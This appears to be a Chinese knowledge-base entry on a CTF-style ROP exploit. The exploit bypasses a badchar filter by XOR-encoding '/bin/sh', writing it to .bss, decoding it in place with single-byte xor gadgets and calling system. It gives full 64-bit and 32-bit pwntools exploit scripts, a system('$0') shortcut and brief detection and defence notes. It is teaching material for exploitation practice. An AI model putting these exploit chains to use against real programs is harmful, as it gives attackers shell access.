---
id: binary-pwn-rop-x64-badchars-xor-encode-bss-inplace-decode
title: 输入坏字符过滤下的 ROP：把 /bin/sh 逐字节 XOR 2 后写入 .bss，再用 xor byte ptr [r10], r12b / xor [r15], r14b gadget 原地解密后调 system
type: scenario
domain: binary
path: binary/pwn/rop
technique: rop-badchars-xor-encode-bss-inplace-decode
tags:
- pwn
- rop
- x64
- x86
- badchar
- xor
- bss
- filter-bypass
- stack-overflow
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:45:07+08:00'
  notes: 已对照原文核对：checkBadchars 坏字符 b i c / 空格 f n s 替换为 0xEB、掩码枚举得 2/3/5/9 可用、XOR2 后写 bss 再逐字节 xor gadget(64位 xor [r15],r14b / 32位 xor [ebx],cl) 原地解密，32位 mov [edi],esi 分两段写，均与原文 exp 一致；PoC 为等价整理，未复跑。
url: /docs/binary/pwn/rop/binary-pwn-rop-x64-badchars-xor-encode-bss-inplace-decode/
draft: false
kb_aliases:
- 坏字符过滤 XOR 绕过 ROP
- badchar XOR 编码 payload
- xor byte ptr 原地解密
- 输入过滤坏字符 b i c / f n s
- ROP 字符串 XOR 2 解密
---

## 一句话结论

当程序在读入后把输入中的坏字符（如 `b i c / 空格 f n s`）统一替换成 `0xEB` 时，直接写 `"/bin/sh"` 或 `"/bin/cat flag.txt"` 会被破坏；可先把字符串逐字节 XOR 一个不含坏字符的掩码（原文选 2）再写入 `.bss`，然后用 `xor byte ptr [r15], r14b; ret`（32 位 `xor byte ptr [ebx], cl; ret`）循环 8 次原地解密回原文，最后 `pop rdi` 调 `system`。64 位一次可写 8 字节，32 位 `mov dword ptr [edi], esi` 只能写 4 字节需分两段；另有 `system("$0")` 的非预期解。

## 原理

- **坏字符替换破坏字面串**：`checkBadchars` 把输入里出现的每个坏字符（原文为 `b`、`i`、`c`、`/`、空格、`f`、`n`、`s`）改写成 `0xEB`。`/bin/sh` 与 `flag.txt` 里都有坏字符，直接写入 bss 后调用 `system` 会拿到 `\xEBbin\xEBsh` 之类无法执行的串。
- **XOR 编码让传输内容避开坏字符**：每个字节 `^ k` 后得到的新字节只要都不在坏字符集合内，就能原样通过过滤。原文脚本枚举 k=1..9，得出 2、3、5、9 都可用，选 k=2：`'/bin/sh\0' ^ 2` 的结果没有坏字符。
- **写入后再原地解密**：程序自带 `xor byte ptr [r15], r14b ; ret`（通过 `pop r14; pop r15; ret` 设「掩码、地址」）或 `xor byte ptr [r10], r12b`；对 bss 中第 i 个字节（i=0..7）各执行一次 `pop r14(2), pop r15(bss+i), xor` 就把该字节还原成原文。因为异或可逆，只需 8 次小循环（32 位同理 8 次 `xor [ebx], cl`）。
- **写入 gadget**：64 位 `mov qword ptr [r13], r12 ; ret`（配 `pop r12; pop r13; ret`，一次 8 字节）；32 位 `mov dword ptr [edi], esi ; ret`（配 `pop esi; pop edi; ret`，一次 4 字节，所以 8 字节字符串分两段写）。
- **为什么成立**：过滤发生在字符层面（比对单字节），而字节本身是语义无关的；只要最终在内存里还原成正确字符串，语义完全不变。XOR 掩码可任意（无需固定为 2），只要编码结果不含坏字符。
- **非预期解**：程序只拦输入字符，`system` 的参数直接用一个不含坏字符的短串 `"$0"`（shell 展开为 argv[0]，即当前程序名/shell 自身）就能起 shell，不必解密；原文指出 32 位版直接调 `system("$0")` 同样可行。

## 触发条件

- 存在栈溢出可控返回地址，无 PIE 或基址已知。
- 输入后程序对坏字符做「逐字节替换」（不是直接拒绝/删掉），需要写字符串的系统调用参数（命令、文件名）。
- 二进制里存在写 gadget（如 `mov [r13], r12; ret`、`mov [edi], esi; ret`）和逐字节 xor gadget（`xor byte ptr [r15], r14b; ret`、`xor byte ptr [ebx], cl; ret`）。
- 存在掩码 k 使 `每个字节 ^ k` 不含坏字符（常见总能找到 1..9 内的 k）。

## 利用步骤

1. 反编译 `checkBadchars` 类函数，列出坏字符集合与替换字节（原文：`b i c / 空格 f n s` → 0xEB）。
2. 找 gadget：写 gadget + 其 pop 对、xor 一字节 gadget + 其 pop 对、`pop rdi; ret`（64 位）、`system` 地址、`.bss` 地址。
3. 用脚本枚举 k=1..9，找「`/bin/sh\0` 每字节 ^ k 后都不在坏字符集合」的掩码（原文选 2，3、5、9 也可）。
4. 64 位：先 `pop r12; pop r13; ret` 写入编码后的 8 字节到 bss（`mov [r13], r12`），再对 8 个字节逐一 `pop r14(2); pop r15(bss+i); xor [r15], r14b`，最后 `pop rdi; p64(bss); p64(system)`。
5. 32 位：按 4 字节分两段写入（`pop esi; pop edi; mov [edi], esi`），再 8 次 `pop ebx; pop ecx; xor [ebx], cl`，最后 `system + 0xdeadbeef + bss`。
6. 发送 payload 验证 shell；若只要求 shell，也可直接 `system("$0")`。

## PoC

64 位（原文示例）：

```python
from pwn import *
p = process('./bin')
system           = 0x4006f0
bss              = 0x601080
pop_r12_r13_ret  = 0x400b3b
mov_r13_r12_ret  = 0x400b34   # mov qword ptr [r13], r12 ; ret
pop_r14_r15_ret  = 0x400b40
xor_r15_r14_ret  = 0x400b30   # xor byte ptr [r15], r14b ; ret
pop_rdi_ret      = 0x400b39

binsh = b'/bin/sh\x00'
xorbinsh = bytes((c ^ 2) for c in binsh)   # 2 是可用掩码之一

payload  = b'a' * (0x20 + 0x08)
payload += p64(pop_r12_r13_ret) + xorbinsh + p64(bss)
payload += p64(mov_r13_r12_ret)
for i in range(len(xorbinsh)):
    payload += p64(pop_r14_r15_ret) + p64(2) + p64(bss + i) + p64(xor_r15_r14_ret)
payload += p64(pop_rdi_ret) + p64(bss) + p64(system)
p.sendline(payload)
p.interactive()
```

32 位（原文示例）：

```python
from pwn import *
p = process('./bin32')
mov_edi_esi_ret = 0x08048893   # mov dword ptr [edi], esi ; ret
pop_esi_edi_ret = 0x08048899
pop_ebx_ecx_ret = 0x08048896
xor_ebx_ecx_ret = 0x08048890   # xor byte ptr [ebx], cl ; ret
system = 0x080484E0
bss    = 0x0804a040

xorbinsh = bytes((c ^ 2) for c in b'/bin/sh\x00')
payload  = b'a' * (0x28 + 0x04)
payload += p32(pop_esi_edi_ret) + xorbinsh[0:4] + p32(bss)
payload += p32(mov_edi_esi_ret)
payload += p32(pop_esi_edi_ret) + xorbinsh[4:8] + p32(bss + 4)
payload += p32(mov_edi_esi_ret)
for i in range(len(xorbinsh)):
    payload += p32(pop_ebx_ecx_ret) + p32(bss + i) + p32(2) + p32(xor_ebx_ecx_ret)
payload += p32(system) + p32(0xdeadbeef) + p32(bss)
p.sendline(payload)
p.interactive()
```

掩码筛选（原文思路）：枚举 k=1..9，检查 `ord(c) ^ k` 均不在坏字符列表，得 2/3/5/9 可用。

## 变体与关联

- 变体：xor gadget 的形态可能不同（`xor byte ptr [r10], r12b` 等，如 fluff 题），按找到的寄存器对改 pop 顺序；32 位也可用其它逐字节写/异或 gadget。
- 变体：不想做原地解密时，可用 `system("$0")` 直接绕过字符墙（见 [[binary-pwn-rop-system-dollar0-bypass-sh-filter]]），或把字符串拆成多个不含坏字符的片段拼接。
- 关联：写 gadget 基础见 [[binary-pwn-rop-x64-mov-r14-r15-arbitrary-write-bss-binsh]]；无直接写 gadget 时的 xor/xchg 组合见 [[binary-pwn-rop-x64-fluff-xor-register-assign-arbitrary-write]]；MIPS 架构的同类 XOR badchar 手法见 [[binary-pwn-rop-mips-bss-string-write-badchars-xor]]。
- 边界：坏字符过滤若是直接拒收/删除，XOR 编码后仍需检查编码值（如 k 选得不好会引入新的坏字符）；栈上有 NUL 限制时需确认地址可用。

## 检测与防御

- 防御：过滤不要只做单字节替换（异或可逆），应拒绝含非法字符的输入或对读入做白名单；对 `system` 等危险调用关闭；开启 PIE/ASLR/Canary/NX。
- 检测：ROP 链/核心转储中出现密集的 xor 单字节 gadget 地址以及同一 bss 地址的递增序列；`.bss` 中出现 `/bin/sh`。
- 响应：crash 报告里连续出现 `pop r14; pop r15; ret` / `xor [..], ..b; ret` 对可判定为 ROP 利用。
